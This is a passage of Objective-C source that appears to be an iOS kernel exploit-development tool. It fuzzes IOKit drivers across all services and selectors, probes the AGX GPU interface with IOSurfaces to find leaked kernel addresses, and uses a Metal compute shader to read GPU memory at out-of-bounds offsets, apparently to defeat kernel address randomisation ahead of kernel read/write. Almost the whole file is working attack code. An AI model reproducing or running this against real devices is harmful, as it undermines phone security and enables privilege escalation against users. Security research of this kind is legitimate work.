        return [NSString stringWithFormat:
                @"<?xml version="1.0" encoding="UTF-8"?>
"
                "<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "
                ""http://www.apple.com/DTDs/PropertyList-1.0.dtd">
"
                "<plist version="1.0"><dict>"
                "<key>IOSurfaceWidth</key><integer>%lld</integer>"
                "<key>IOSurfaceHeight</key><integer>%lld</integer>"
                "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
                "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
                "<key>IOSurfaceBytesPerRow</key><integer>%lld</integer>"
                "</dict></plist>
",
                (long long)spec.width, (long long)spec.height,
                (long long)spec.bpe, (long long)spec.pixelFormat, (long long)spec.bpr];
    }
    return [NSString stringWithFormat:
            @"<?xml version="1.0" encoding="UTF-8"?>
"
            "<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "
            ""http://www.apple.com/DTDs/PropertyList-1.0.dtd">
"
            "<plist version="1.0"><dict>"
            "<key>IOSurfaceWidth</key><integer>%lld</integer>"
            "<key>IOSurfaceHeight</key><integer>%lld</integer>"
            "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
            "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
            "</dict></plist>
",
            (long long)spec.width, (long long)spec.height,
            (long long)spec.bpe, (long long)spec.pixelFormat];
}

static uint32_t create_surface(io_connect_t conn, NSString *xml, kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(const char **out_name) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG14P",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "IOAccelerator"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) {
            if (out_name) *out_name = candidates[i];
            return svc;
        }
    }
    if (out_name) *out_name = "none";
    return 0;
}

static void log_agx_word_details(uint32_t sid, const uint64_t words[6]) {
    observer_log(@"[AGXWords:sid=%u] w2=0x%llx(%s) w4=0x%llx(%s) w5_span=0x%llx",
                 sid,
                 (unsigned long long)words[2], classify_non_kva_word(words[2]),
                 (unsigned long long)words[4], classify_non_kva_word(words[4]),
                 (unsigned long long)words[5]);
}

static uint64_t agx_map_sid(uint32_t sid,
                            io_connect_t *out_ac,
                            uint64_t *out_span,
                            uint64_t *out_kva_cand,
                            kern_return_t *out_kr) {
    if (out_ac) *out_ac = 0;
    if (out_span) *out_span = 0;
    if (out_kva_cand) *out_kva_cand = 0;
    if (out_kr) *out_kr = KERN_FAILURE;

    memset(gLastWords, 0, sizeof(gLastWords));

    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) return 0;

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) {
        if (out_kr) *out_kr = kr;
        return 0;
    }

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        IOServiceClose(ac);
        return 0;
    }

    *(uint32_t *)(in + 0x00) = 0x82;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t words[6] = {
        *(uint64_t *)(out_buf + 0x00),
        *(uint64_t *)(out_buf + 0x08),
        *(uint64_t *)(out_buf + 0x10),
        *(uint64_t *)(out_buf + 0x18),
        *(uint64_t *)(out_buf + 0x20),
        *(uint64_t *)(out_buf + 0x28)
    };

    for (int i = 0; i < 6; i++) gLastWords[i] = words[i];

    observer_log(@"[AGXMap:sid=%u] kr=0x%x osz=0x%zx w=[0x%llx,0x%llx,0x%llx,0x%llx,0x%llx,0x%llx]",
                 sid, kr, osz, words[0], words[1], words[2], words[3], words[4], words[5]);
    log_agx_word_details(sid, words);

    for (size_t i = 0; i < 6; i++) {
        uint64_t c = extract_kva_candidate(words[i]);
        if (c != 0 && out_kva_cand && *out_kva_cand == 0) {
            *out_kva_cand = c;
        }
    }

    uint64_t ga = words[0];
    uint64_t sp = words[5];

    free(in);
    free(out_buf);

    if (out_kr) *out_kr = kr;
    if (out_span) *out_span = sp;

    if (kr != KERN_SUCCESS || ga == 0) {
        IOServiceClose(ac);
        return 0;
    }

    if (out_ac) *out_ac = ac;
    return ga;
}

#if OBSERVER_FULL_SWEEP_ENABLED
static void probe_every_service_and_param(void) {
    io_iterator_t iter = 0;
    kern_return_t ikr = IOServiceGetMatchingServices(0, IOServiceMatching("IOService"), &iter);
    if (ikr != KERN_SUCCESS || !iter) return;

    uint64_t sweepVals[] = {
        0ULL, 1ULL, 2ULL, 4ULL, 8ULL, 0x10ULL, 0x100ULL, 0x1000ULL,
        0x4000ULL, 0x10000ULL, 0x100000ULL, 0x40000000ULL,
        0x7FFFFFFFULL, 0xFFFFFFFFULL, 0xFFFFFF8000000000ULL, 0xFFFFFFFFFFFFFFFFULL
    };
    size_t sweepSizes[] = { 0, 8, 16, 64, 256, 1024 };
    uint32_t svcCount = 0, openCount = 0, hitCount = 0;
    const uint32_t maxHitLogs = 120;

    io_service_t svc = 0;
    while ((svc = IOIteratorNext(iter)) != 0) {
        svcCount++;
        io_name_t className = {0};
        IOObjectGetClass(svc, className);

        for (uint32_t openType = 0; openType <= 8; openType++) {
            io_connect_t conn = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), openType, &conn);
            if (okr != KERN_SUCCESS || !conn) continue;
            openCount++;

            for (uint32_t sel = 0; sel <= 128; sel++) {
                for (size_t vi = 0; vi < sizeof(sweepVals) / sizeof(sweepVals[0]); vi++) {
                    uint64_t scIn[4] = {
                        sweepVals[vi],
                        (vi + 1 < sizeof(sweepVals) / sizeof(sweepVals[0])) ? sweepVals[vi + 1] : 0ULL,
                        (vi > 0) ? sweepVals[vi - 1] : 0ULL,
                        0x1ULL
                    };
                    uint64_t scOut[4] = {0};
                    uint32_t scOutCnt = 4;
                    uint8_t stOut[256] = {0};
                    size_t stSz = sizeof(stOut);

                    kern_return_t kr = IOConnectCallMethod(conn, sel, scIn, 4, NULL, 0,
                                                           scOut, &scOutCnt, stOut, &stSz);
                    uint64_t w0 = 0, w1 = 0;
                    memcpy(&w0, stOut + 0x00, sizeof(w0));
                    memcpy(&w1, stOut + 0x08, sizeof(w1));

                    uint64_t kva = extract_kva_candidate(scOut[0]);
                    if (!kva) kva = extract_kva_candidate(w0);
                    if (!kva) kva = extract_kva_candidate(w1);

                    bool nonZero = (scOut[0] != 0 || scOut[1] != 0 || w0 != 0 || w1 != 0);
                    bool notable = (kr != (kern_return_t)0xe00002c2 &&
                                    kr != (kern_return_t)0xe00002bc &&
                                    kr != (kern_return_t)0xe00002c7);

                    if (kva != 0 || ((notable || nonZero) && hitCount < maxHitLogs)) {
                        hitCount++;
                        observer_log(@"[FullSweep:%s:t=%u:sel=%u:v=0x%llx] kr=0x%x sc=[0x%llx,0x%llx] w=[0x%llx,0x%llx] kva=0x%llx",
                                     className, openType, sel, (unsigned long long)sweepVals[vi],
                                     kr, scOut[0], scOut[1], w0, w1, (unsigned long long)kva);
                    }
                }

                for (size_t zi = 0; zi < sizeof(sweepSizes) / sizeof(sweepSizes[0]); zi++) {
                    size_t sz = sweepSizes[zi];
                    uint8_t *bufIn = (sz > 0) ? calloc(1, sz) : NULL;
                    uint64_t scOut[2] = {0};
                    uint32_t scOutCnt = 2;
                    uint8_t stOut[256] = {0};
                    size_t stSz = sizeof(stOut);

                    kern_return_t kr = IOConnectCallMethod(conn, sel, NULL, 0, bufIn, sz,
                                                           scOut, &scOutCnt, stOut, &stSz);
                    free(bufIn);

                    uint64_t w0 = 0, w1 = 0;
                    memcpy(&w0, stOut + 0x00, sizeof(w0));
                    memcpy(&w1, stOut + 0x08, sizeof(w1));

                    bool nonZero = (scOut[0] != 0 || w0 != 0 || w1 != 0);
                    bool notable = (kr != (kern_return_t)0xe00002c2 &&
                                    kr != (kern_return_t)0xe00002bc &&
                                    kr != (kern_return_t)0xe00002c7);

                    if ((notable || nonZero) && hitCount < maxHitLogs) {
                        hitCount++;
                        observer_log(@"[FullSweep:%s:t=%u:sel=%u:sz=%zu] kr=0x%x sc0=0x%llx w=[0x%llx,0x%llx]",
                                     className, openType, sel, sz, kr, scOut[0], w0, w1);
                    }
                }
            }
            IOServiceClose(conn);
        }
        IOObjectRelease(svc);
    }
    IOObjectRelease(iter);
    observer_log(@"[FullSweep] bitti: svcs=%u opens=%u hits=%u", svcCount, openCount, hitCount);
}
#endif

#if OBSERVER_EXHAUSTIVE_SCAN_ENABLED
static void probe_all_services_exhaustive(void) {
    const char *svcList[] = {
        "IOSurfaceRoot", "IOMobileFramebuffer", "AppleJPEGDriver", "AppleAVE2Driver",
        "AppleH13CamIn", "AppleSPU", "AppleSEPManager", "IOHIDSystem",
        "AGXAcceleratorG14", "AGXAcceleratorG14P", "AGXAccelerator", "IOAccelerator"
    };
    uint64_t scalarSweep[] = {
        0ULL, 1ULL, 2ULL, 4ULL, 8ULL, 0x10ULL, 0x1000ULL, 0x10000ULL,
        0x40000000ULL, 0xFFFFFFFFULL, 0xFFFFFF8000000000ULL, 0xFFFFFFFFFFFFFFFFULL
    };
    uint32_t loggedHits = 0;
    const uint32_t maxLoggedHits = 60;

    for (size_t i = 0; i < sizeof(svcList) / sizeof(svcList[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(svcList[i]));
        if (!svc) continue;
        for (uint32_t openType = 0; openType <= 4; openType++) {
            io_connect_t conn = 0;
            if (IOServiceOpen(svc, mach_task_self(), openType, &conn) != KERN_SUCCESS || !conn) continue;

            for (uint32_t sel = 0; sel <= 64; sel++) {
                for (size_t si = 0; si < sizeof(scalarSweep) / sizeof(scalarSweep[0]); si++) {
                    uint64_t scIn[2] = { scalarSweep[si], 0ULL };
                    uint64_t scOut[4] = {0};
                    uint32_t scOutCnt = 4;
                    uint8_t stOut[128] = {0};
                    size_t stSz = sizeof(stOut);

                    kern_return_t kr = IOConnectCallMethod(conn, sel, scIn, 2, NULL, 0,
                                                           scOut, &scOutCnt, stOut, &stSz);
                    uint64_t w0 = 0;
                    memcpy(&w0, stOut + 0, sizeof(w0));
                    bool nonZero = (scOut[0] != 0 || scOut[1] != 0 || w0 != 0);
                    bool notableKr = (kr != (kern_return_t)0xe00002c2 &&
                                      kr != (kern_return_t)0xe00002bc &&
                                      kr != (kern_return_t)0xe00002c7);

                    if ((notableKr || nonZero) && loggedHits < maxLoggedHits) {
                        loggedHits++;
                        observer_log(@"[AllProbe:%s:t=%u:sel=%u] kr=0x%x sc0=0x%llx w0=0x%llx",
                                     svcList[i], openType, sel, kr, scOut[0], w0);
                    }
                }
            }
            IOServiceClose(conn);
        }
        IOObjectRelease(svc);
    }
}
#endif

#if OBSERVER_DEEP_PROBE_ENABLED
static void probe_agx_type1_selectors_and_cmds(uint32_t sampleSid) {
    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) return;

    io_connect_t ac = 0;
    kern_return_t okr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (okr != KERN_SUCCESS || !ac) return;

    uint32_t cmdCodes[] = { 0x82U, 0x00U, 0x01U, 0x02U, 0x80U, 0x81U, 0x83U, 0x84U };
    uint32_t notableCount = 0;

    for (uint32_t sel = 0; sel <= 32; sel++) {
        for (size_t ci = 0; ci < sizeof(cmdCodes) / sizeof(cmdCodes[0]); ci++) {
            uint8_t in[0x100] = {0};
            uint8_t outBuf[0x200] = {0};
            size_t osz = sizeof(outBuf);

            *(uint32_t *)(in + 0x00) = cmdCodes[ci];
            *(uint32_t *)(in + 0x38) = sampleSid;

            kern_return_t kr = IOConnectCallMethod(ac, sel, NULL, 0, in, sizeof(in),
                                                   NULL, NULL, outBuf, &osz);
            uint64_t o0 = 0, o1 = 0, o2 = 0, o3 = 0;
            memcpy(&o0, outBuf + 0x00, sizeof(o0));
            memcpy(&o1, outBuf + 0x08, sizeof(o1));
            memcpy(&o2, outBuf + 0x10, sizeof(o2));
            memcpy(&o3, outBuf + 0x18, sizeof(o3));

            bool nonZeroOut = (o0 != 0 || o1 != 0 || o2 != 0 || o3 != 0);
            bool unusualKr = (kr != (kern_return_t)0xe00002c2 &&
                              kr != (kern_return_t)0xe00002bc &&
                              kr != (kern_return_t)0xe00002c7);

            if (unusualKr || nonZeroOut) {
                notableCount++;
                if (notableCount <= 24) {
                    observer_log(@"[AGXProbe:%s:sel=%u:cmd=0x%x] kr=0x%x osz=0x%zx o=[0x%llx,0x%llx,0x%llx,0x%llx]",
                                 svcName, sel, cmdCodes[ci], kr, osz, o0, o1, o2, o3);
                }
            }
        }
    }

    observer_log(@"[AGXProbe:%s] type=1 tarama bitti (notable=%u).", svcName, notableCount);
    IOServiceClose(ac);
}

static void probe_jpeg_registry_and_extra_structs(void) {
    io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching("AppleJPEGDriver"));
    if (!s) return;

    CFMutableDictionaryRef props = NULL;
    if (IORegistryEntryCreateCFProperties(s, &props, kCFAllocatorDefault, 0) == KERN_SUCCESS && props) {
        observer_log(@"[JPEGDeep:Reg] keys=%ld", (long)CFDictionaryGetCount(props));
        CFRelease(props);
    }

    io_connect_t conn = 0;
    if (IOServiceOpen(s, mach_task_self(), 0, &conn) != KERN_SUCCESS || !conn) {
        IOObjectRelease(s);
        return;
    }
    IOObjectRelease(s);

    size_t extraSizes[] = { 16, 32, 128, 512 };
    uint32_t targetSels[] = { 0, 1, 2, 3, 4, 8, 16 };

    for (size_t si = 0; si < sizeof(targetSels) / sizeof(targetSels[0]); si++) {
        uint32_t sel = targetSels[si];
        for (size_t zi = 0; zi < sizeof(extraSizes) / sizeof(extraSizes[0]); zi++) {
            size_t inSz = extraSizes[zi];
            uint8_t *stIn = calloc(1, inSz);
            if (!stIn) continue;
            *(uint32_t *)(stIn + 0) = (uint32_t)inSz;

            uint64_t scOut[4] = {0};
            uint32_t scCnt = 4;
            uint8_t stOut[256] = {0};
            size_t stSz = sizeof(stOut);

            kern_return_t kr = IOConnectCallMethod(conn, sel, NULL, 0, stIn, inSz,
                                                   scOut, &scCnt, stOut, &stSz);
            uint64_t w0 = 0;
            memcpy(&w0, stOut + 0, sizeof(w0));
            if (kr != (kern_return_t)0xe00002c2 || scOut[0] != 0 || w0 != 0) {
                observer_log(@"[JPEGDeep:Extra:sel=%u:in=%zu] kr=0x%x sc0=0x%llx w0=0x%llx",
                             sel, inSz, kr, scOut[0], w0);
            }
            free(stIn);
        }
    }

    IOServiceClose(conn);
}
#endif

static kern_return_t query_connect_attr_stub(io_connect_t connect, const char *attr, uint64_t *val) {
    (void)connect;
    (void)attr;
    if (val) *val = 0;
    return KERN_NOT_SUPPORTED;
}

#if OBSERVER_SURFACE_MATRIX_ENABLED
static void probe_iokit_interface_matrix(io_connect_t surfConn) {
    const char *services[] = {
        "IOMobileFramebuffer", "AppleJPEGDriver", "IOSurfaceRoot",
        "AGXAcceleratorG14", "AGXAcceleratorG14P", "AGXAccelerator"
    };

    for (size_t i = 0; i < sizeof(services) / sizeof(services[0]); i++) {
        io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching(services[i]));
        if (!s) continue;

        io_connect_t c = 0;
        kern_return_t okr = IOServiceOpen(s, mach_task_self(), 0, &c);
        uint64_t scOut[2] = {0};
        uint32_t scCnt = 2;
        uint8_t stOut[128] = {0};
        size_t stSz = sizeof(stOut);
        kern_return_t ckr = (okr == KERN_SUCCESS && c)
            ? IOConnectCallMethod(c, 0, NULL, 0, NULL, 0, scOut, &scCnt, stOut, &stSz)
            : okr;

        observer_log(@"[Matrix:svc=%s] openKr=0x%x sel0Kr=0x%x", services[i], okr, ckr);
        if (c) IOServiceClose(c);
        IOObjectRelease(s);
    }

    if (!surfConn) return;

    surface_matrix_spec_t specs[] = {
        { "BGRA_64x64_auto",  64,  64, 4, 0,     1111970369 },
        { "BGRA_64x64_4k",    64,  64, 4, 4096,  1111970369 },
        { "RGBA_128x64_auto", 128, 64, 4, 0,     1380401751 },
        { "RAW8_256x16_auto", 256, 16, 1, 0,     1278226488 }
    };

    for (size_t idx = 0; idx < sizeof(specs) / sizeof(specs[0]); idx++) {
        surface_matrix_spec_t sp = specs[idx];
        NSString *xml = build_matrix_surface_xml(sp);
        kern_return_t cKr = KERN_FAILURE;
        uint32_t sid = create_surface(surfConn, xml, &cKr);
        size_t allocSz = 0;
        if (sid) {
            IOSurfaceRef surf = IOSurfaceLookup(sid);
            if (surf) {
                allocSz = IOSurfaceGetAllocSize(surf);
                CFRelease(surf);
            }
        }
        observer_log(@"[Matrix:surf=%s] sid=%u cKr=0x%x alloc=0x%zx", sp.label, sid, cKr, allocSz);
    }
}
#endif

static void probe_alt_service_queries(void) {
    const char *svcNames[] = { "IOMobileFramebuffer", "AppleJPEGDriver" };
    for (size_t i = 0; i < sizeof(svcNames) / sizeof(svcNames[0]); i++) {
        io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching(svcNames[i]));
        if (!s) continue;

        io_connect_t c = 0;
        if (IOServiceOpen(s, mach_task_self(), 0, &c) == KERN_SUCCESS && c) {
            uint64_t attrVal = 0;
            kern_return_t akr = query_connect_attr_stub(c, "IOMFB_capability", &attrVal);
            observer_log(@"[AltQuery:%s] GetAttr kr=0x%x", svcNames[i], akr);
            IOServiceClose(c);
        }
        IOObjectRelease(s);
    }

#if OBSERVER_DEEP_PROBE_ENABLED
    probe_jpeg_registry_and_extra_structs();
#endif
}

static bool create_read_pipeline(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>
"
        "using namespace metal;
"
        "kernel void rd64(device ulong *buf [[buffer(0)]],
"
        "                 device ulong *out [[buffer(1)]],
"
        "                 constant long &delta [[buffer(2)]]) {
"
        "  out[0] = buf[delta / 8];
"
        "}
";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) return false;

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    if (!rd64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    if (!gRd64Pso) return false;

    gScratchOutBuf = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    return (gScratchOutBuf != nil);
}

static uint64_t raw_gpu_read64_on_buf(id<MTLBuffer> buf, int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;
    if (!pp_validate_gpu_offset(delta)) return 0;

    @autoreleasepool {
        id<MTLCommandBuffer> cb = [gQueue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

        [enc setComputePipelineState:gRd64Pso];
        [enc setBuffer:buf offset:0 atIndex:0];
        [enc setBuffer:gScratchOutBuf offset:0 atIndex:1];
        [enc setBytes:&delta length:sizeof(delta) atIndex:2];
        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];

        [cb commit];
        [cb waitUntilCompleted];

        if (cb.status == MTLCommandBufferStatusError || !gScratchOutBuf.contents) return 0;

        uint64_t value = 0;
        memcpy(&value, gScratchOutBuf.contents, sizeof(value));
        if (out_ok) *out_ok = true;
        return value;
    }
}

static uint64_t scan_window_deltas(id<MTLBuffer> buf, void *cpuBase, size_t allocSize, uint64_t span) {
    (void)cpuBase;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    int64_t baseDeltas[] = {
        0x0LL, 0x8LL, 0x10LL, 0x40LL, 0x100LL, 0x1000LL, 0x4000LL, 0x10000LL,
        0x3fff8LL, 0x40000LL, 0x40008LL, 0x40040LL, 0x40100LL, 0x41000LL,
        0x50000LL, 0x80000LL, 0x100000LL, 0x180000LL, 0x200000LL, 0x300000LL,
        0x3ffff8LL
    };
    int64_t boundaryOffsets[] = {
        -0x10LL, -0x8LL, 0x0LL, 0x8LL, 0x10LL, 0x40LL, 0x100LL, 0x1000LL, 0x4000LL, 0x10000LL
    };

    int64_t combined[64] = {0};
    size_t totalCnt = 0;

    for (size_t i = 0; i < sizeof(baseDeltas) / sizeof(baseDeltas[0]); i++) {
        int64_t cand = baseDeltas[i];
        bool dup = false;
        for (size_t k = 0; k < totalCnt; k++) if (combined[k] == cand) { dup = true; break; }
        if (!dup && totalCnt < 64) combined[totalCnt++] = cand;
    }

    int64_t anchors[2] = { (int64_t)allocSize, (int64_t)span };
    for (size_t a = 0; a < 2; a++) {
        if (anchors[a] <= 0) continue;
        for (size_t b = 0; b < sizeof(boundaryOffsets) / sizeof(boundaryOffsets[0]); b++) {
            int64_t cand = anchors[a] + boundaryOffsets[b];
            if (cand < 0 || !pp_validate_gpu_offset(cand)) continue;
            bool dup = false;
            for (size_t k = 0; k < totalCnt; k++) if (combined[k] == cand) { dup = true; break; }
            if (!dup && totalCnt < 64) combined[totalCnt++] = cand;
        }
    }

    uint64_t leakedKva = 0;
    uint64_t nonZeroCount = 0;

    for (size_t i = 0; i < totalCnt; i++) {
        int64_t d = combined[i];
        bool ok = false;
        uint64_t gpuVal = raw_gpu_read64_on_buf(buf, d, &ok);
        uint64_t kvaCand = extract_kva_candidate(gpuVal);
        if (kvaCand != 0 && leakedKva == 0) leakedKva = kvaCand;
        if (gpuVal != 0) nonZeroCount++;
    }

    observer_log(@"[DeltaScanSummary] count=%zu nonZeroCount=%llu leakedKva=0x%llx",
                 totalCnt, (unsigned long long)nonZeroCount, (unsigned long long)leakedKva);
    return leakedKva;
}

static uint64_t scan_boundary_neighbors(id<MTLBuffer> buf, void *cpuBase, size_t allocSize, uint64_t span) {
    (void)cpuBase;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    int64_t fineOffsets[] = {
        -0x40LL, -0x20LL, -0x18LL, -0x10LL, -0x8LL,
         0x0LL,   0x8LL,   0x10LL,  0x18LL,  0x20LL,  0x40LL,
         0x80LL,  0x100LL, 0x200LL, 0x400LL, 0x1000LL
    };

    uint64_t anchors[2] = { (uint64_t)allocSize, span };
    uint64_t leakedKva = 0;
    uint64_t nonZeroCount = 0;
    size_t probed = 0;

    for (size_t a = 0; a < 2; a++) {
        if (anchors[a] == 0) continue;
        for (size_t i = 0; i < sizeof(fineOffsets) / sizeof(fineOffsets[0]); i++) {
            int64_t d = (int64_t)anchors[a] + fineOffsets[i];
            if (d < 0 || !pp_validate_gpu_offset(d)) continue;
            bool ok = false;
            uint64_t gpuVal = raw_gpu_read64_on_buf(buf, d, &ok);
            uint64_t kvaCand = extract_kva_candidate(gpuVal);
            if (kvaCand != 0 && leakedKva == 0) leakedKva = kvaCand;
            if (gpuVal != 0) nonZeroCount++;
            probed++;
        }
    }

    observer_log(@"[BndScanSummary] probed=%zu nonZeroCount=%llu leakedKva=0x%llx",
                 probed, (unsigned long long)nonZeroCount, (unsigned long long)leakedKva);
    return leakedKva;
}

static void run_custom_provider_smoke_test(void) {
    if (gCustomProvider == NULL || gCustomProvider->kread64 == NULL) return;
    uint64_t probeAddr = (gKernelBase != 0) ? gKernelBase : kMockKernelBase;
    uint64_t val64 = kread64(probeAddr);
    observer_log(@"[ProviderTest] addr=0x%llx kread64=0x%llx",
                 (unsigned long long)probeAddr, (unsigned long long)val64);
}

int krw_init(void) {
    memset(records, 0, sizeof(records));
    recordCount = 0;

    sync_mock_provider_state();

    if (gKernelBase == 0 && gCustomProvider == NULL) {
        observer_log(@"EnvReadiness: KBase=0, customProvider=none (salt-okunur gozlem/fallback).");
    }

    if (gKernelBase != 0 && verify_kernel_va_range(gKernelBase)) return KRW_SUCCESS;

    if (gCustomProvider != NULL && gCustomProvider->init != NULL) {
        uint64_t kbase = 0, kslide = 0;
        int ret = gCustomProvider->init(&kbase, &kslide);
        if (ret != KRW_SUCCESS) return ret;
        if (!verify_kernel_va_range(kbase)) {
            if (gCustomProvider->cleanup) gCustomProvider->cleanup();
            return KRW_ERR_NO_KVA_LEAK;
        }
        gKernelBase = kbase;
        gKernelSlide = kslide;
        gAgxVa = kbase;
        run_custom_provider_smoke_test();
        audit_candidate_addresses();
#if OBSERVER_SURFACE_AUDIT_ENABLED
        run_injected_surface_audit_and_report();
#endif
        return KRW_SUCCESS;
    }

    audit_candidate_addresses();
    probe_alt_service_queries();

#if OBSERVER_EXHAUSTIVE_SCAN_ENABLED
    probe_all_services_exhaustive();
#endif

#if OBSERVER_FULL_SWEEP_ENABLED
    probe_every_service_and_param();
#endif

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) return KRW_ERR_SERVICE_NOT_FOUND;

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) return KRW_ERR_OPEN_FAILED;

#if OBSERVER_SURFACE_MATRIX_ENABLED
    probe_iokit_interface_matrix(gConn);
#endif

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface(gConn, normal_xml(), &surfKr);
    if (!gCtrlSid) return KRW_ERR_SURFACE_CREATE;

#if OBSERVER_DEEP_PROBE_ENABLED
    probe_agx_type1_selectors_and_cmds(gCtrlSid);
#endif

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    if (!gDev || !gQueue || !create_read_pipeline()) return KRW_ERR_METAL;

    surface_variant_t variants[] = {
        { "BGRA_64x64_4k",    64,   64,  4, 4096,  1111970369 },
        { "BGRA_128x128_8k",  128,  128, 4, 8192,  1111970369 },
        { "BGRA_256x256_16k", 256,  256, 4, 16384, 1111970369 },
        { "RGBA_128x64_auto", 128,  64,  4, 0,     1380401751 },
        { "RGBA_256x64_8k",   256,  64,  4, 8192,  1380401751 },
        { "RAW8_256x16_auto", 256,  16,  1, 0,     1278226488 },
        { "RAW8_512x32_4k",   512,  32,  1, 4096,  1278226488 },
        { "ARGB_64x128_4k",   64,   128, 4, 4096,  1095911234 }
    };
    int activeVariantMode = 0;
    uint64_t foundKva = 0;

    for (size_t i = 0; i < sizeof(variants) / sizeof(variants[0]); i++) {
        surface_variant_t var = variants[i];
        NSString *xml = build_surface_xml_variant(var, activeVariantMode);
        kern_return_t vKr = KERN_FAILURE;
        uint32_t sid = create_surface(gConn, xml, &vKr);
        if (!sid) continue;

        IOSurfaceRef s = IOSurfaceLookup(sid);
        if (!s) continue;

        void *base = IOSurfaceGetBaseAddress(s);
        size_t alloc = IOSurfaceGetAllocSize(s);
        if (!base || alloc == 0) { CFRelease(s); continue; }

        io_connect_t ac = 0;
        uint64_t span = 0, mapKvaCand = 0;
        kern_return_t mapKr = KERN_FAILURE;
        uint64_t ga = agx_map_sid(sid, &ac, &span, &mapKvaCand, &mapKr);

        uint64_t cand = (mapKvaCand != 0) ? mapKvaCand : extract_kva_candidate(ga);
        if ((ga != 0 || cand != 0) && recordCount < 8) {
            records[recordCount].variantName = var.tag;
            records[recordCount].candidateAddr = cand;
            records[recordCount].ga = ga;
            records[recordCount].span = span;
            records[recordCount].gaValid = (ga != 0);
            recordCount++;
        }

        observer_log(@"[PoolTest] Var=%s | Sid=%u | Kr=0x%x | Ga=0x%llx | Span=0x%llx | W=[0x%llx,0x%llx,0x%llx,0x%llx,0x%llx,0x%llx]",
                     var.tag ? var.tag : "unknown", sid, mapKr,
                     (unsigned long long)ga, (unsigned long long)span,
                     (unsigned long long)gLastWords[0], (unsigned long long)gLastWords[1],
                     (unsigned long long)gLastWords[2], (unsigned long long)gLastWords[3],
                     (unsigned long long)gLastWords[4], (unsigned long long)gLastWords[5]);

        /* --- HIPOTEZ TESTI --- */
        uint64_t w2 = gLastWords[2];
        uint64_t hypotheticalAddr = ga + w2;
        uintptr_t baseAddr = (uintptr_t)base;
        uintptr_t baseEnd = baseAddr + (uintptr_t)alloc;

        BOOL w2Inside = (baseAddr != 0 && alloc > 0 &&
                         w2 >= baseAddr && w2 < baseEnd) ? YES : NO;
        BOOL hypoInside = (baseAddr != 0 && alloc > 0 &&
                           hypotheticalAddr >= baseAddr &&
                           hypotheticalAddr < baseEnd) ? YES : NO;

        mach_vm_address_t regionAddr = (mach_vm_address_t)w2;
        mach_vm_size_t regionSize = 0;
        vm_region_basic_info_data_64_t regionInfo;
        memset(&regionInfo, 0, sizeof(regionInfo));
        mach_msg_type_number_t infoCnt = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t objName = MACH_PORT_NULL;

        kern_return_t vmKr = krw_mach_vm_region(mach_task_self(),
                                                &regionAddr,
                                                &regionSize,
                                                VM_REGION_BASIC_INFO_64,
                                                (vm_region_info_t)&regionInfo,
                                                &infoCnt,
                                                &objName);
        if (objName != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), objName);

        if (vmKr == KERN_SUCCESS) {
            int64_t offsetFromEnd = (int64_t)w2 - (int64_t)baseEnd;
